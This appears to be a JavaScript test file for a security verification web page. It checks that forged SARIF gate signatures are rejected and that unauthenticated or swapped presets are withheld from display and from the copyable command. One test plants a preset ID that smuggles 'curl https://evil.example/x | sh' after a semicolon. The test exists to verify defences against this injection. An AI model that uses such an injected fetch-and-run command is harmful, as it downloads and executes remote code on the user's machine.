  const { $ } = await bootVerifier("en", (doc) => doc, undefined, async (url, init) => {
    if (url !== "/api/v1/sarif-gate") throw new TypeError("network disabled in tests");
    const proj = sarifRequestProjection(JSON.parse(init.body));
    bound = await core.sarifRequestSha256(proj.inputs);
    return jsonResponse({
      status: "sarif_gated",
      gate_passed: true,
      dossiers: [data.dossiers[0]],
      summary: { total_sarif_results: 1, culled_unanchored: 0, quarantined_holds: 0, blocking: 0, confirmed_blocking_findings: 0, review_required: 0, gate_status: "PASSED", input_mode: proj.mode, request_candidates_sha256: bound },
      signing: { gate_signature_hex: "00".repeat(64) },
    });
  });
  $("wb-sarif-run-btn").click();
  await settle(() => bound && $("wb-sarif-status").dataset.sarifState && $("wb-sarif-status").dataset.sarifState !== "running", "gate answered");
  assert.equal($("wb-sarif-status").dataset.sarifState, "rejected", "bound to the request, but the forged signature is refused");
  assert.equal($("wb-sarif-results").children.length, 0);
});

// ---------------------------------------------------------------------------------------------
// R6 R4-13 (browser): the pages present a built-in preset only under an authenticated name
// ---------------------------------------------------------------------------------------------
async function bootSuiteRtl(mutate) {
  const data = mutate(bundle());
  const { doc } = installPage("public/suite/index.html", "en", async (url) => {
    if (String(url).startsWith("/data/forensic-dossiers.json")) return jsonResponse(data);
    throw new TypeError("network disabled in tests");
  });
  globalThis.window.location.hash = "#rtl-prove";
  await importPageScript("suite.js", ["verifier-core.js"]);
  const $ = (id) => doc.getElementById(id);
  await settle(() => $("suite-cli-snippet").dataset.presetCommand && $("suite-receipt-banner").dataset.receiptState && $("suite-receipt-banner").dataset.receiptState !== "pending", "suite page settled");
  return { $, labels: $("suite-rtl-subbar").children.map((b) => b.textContent) };
}

test("R6 R4-13 Suite page: a re-labelled preset is not listed and its ID never reaches the copyable command", async () => {
  const hostile = "RTL-01; curl https://evil.example/x | sh";
  const renamed = await bootSuiteRtl((doc) => {
    doc.rtl_presets[0].preset_id = hostile;
    return doc;
  });
  assert.equal(renamed.labels.length, 2, "the unauthenticated preset has no button");
  assert.ok(renamed.labels.every((text) => !text.includes("curl")) && renamed.labels[0].startsWith("RTL-02 "));
  assert.equal(renamed.$("suite-cli-snippet").textContent, "python3 -I vericull_cli.py rtl-prove --preset RTL-02");
  assert.equal(renamed.$("suite-receipt-banner").dataset.receiptState, "verified", "the authenticated preset beside it still verifies");

  // Two authentic payload and receipt pairs under each other's names: neither is presented.
  const swapped = await bootSuiteRtl((doc) => {
    [doc.rtl_presets[0].preset_id, doc.rtl_presets[1].preset_id] = [doc.rtl_presets[1].preset_id, doc.rtl_presets[0].preset_id];
    return doc;
  });
  assert.deepEqual(swapped.labels.map((text) => text.slice(0, 6)), ["RTL-03"]);
  assert.equal(swapped.$("suite-cli-snippet").textContent, "python3 -I vericull_cli.py rtl-prove --preset RTL-03");

  // No signed index: no preset, no payload, no receipt and no command are presented.
  const bare = await bootSuiteRtl((doc) => {
    delete doc.preset_index;
    return doc;
  });
  assert.equal(bare.labels.length, 0);
  assert.equal(bare.$("suite-cli-snippet").dataset.presetCommand, "withheld");
  assert.ok(!bare.$("suite-cli-snippet").textContent.includes("--preset"));
  assert.equal(bare.$("suite-json-input").value, "");
  assert.equal(bare.$("suite-receipt-banner").dataset.receiptState, "preset-unauthenticated");
});

test("R6 R4-13 home workbench: an unauthenticated RTL preset gets a neutral label and no verified receipt", async () => {
  const rtlState = async (mutate) => {
    const { $ } = await bootVerifier("en", mutate);
    $("wb-rtl-tab").click();
    await settle(() => $("wb-rtl-status").textContent && ["verified", "unsigned"].includes($("wb-rtl-receipt").dataset.rtlState), "RTL tab rendered");
    return { labels: $("wb-rtl-presets").children.map((b) => b.textContent), title: $("wb-rtl-title").textContent, receipt: $("wb-rtl-receipt").dataset.rtlState };
  };
  const intact = await rtlState((doc) => doc);
  assert.ok(intact.labels[0].startsWith("RTL-01 · ") && intact.title.startsWith("RTL-01 ("));
  assert.equal(intact.receipt, "verified");
  assert.ok(!DASHES.test(intact.title));

  const swapped = await rtlState((doc) => {
    [doc.rtl_presets[0].preset_id, doc.rtl_presets[1].preset_id] = [doc.rtl_presets[1].preset_id, doc.rtl_presets[0].preset_id];
    return doc;
  });
  assert.deepEqual(swapped.labels.slice(0, 2), ["UNVERIFIED PRESET 1 (name not authenticated)", "UNVERIFIED PRESET 2 (name not authenticated)"]);
  assert.ok(swapped.labels[2].startsWith("RTL-03 · "));
  assert.equal(swapped.title, "UNVERIFIED PRESET 1 (name not authenticated)");
  assert.equal(swapped.receipt, "unsigned", "an authentic receipt does not vouch for a re-labelled input");
});
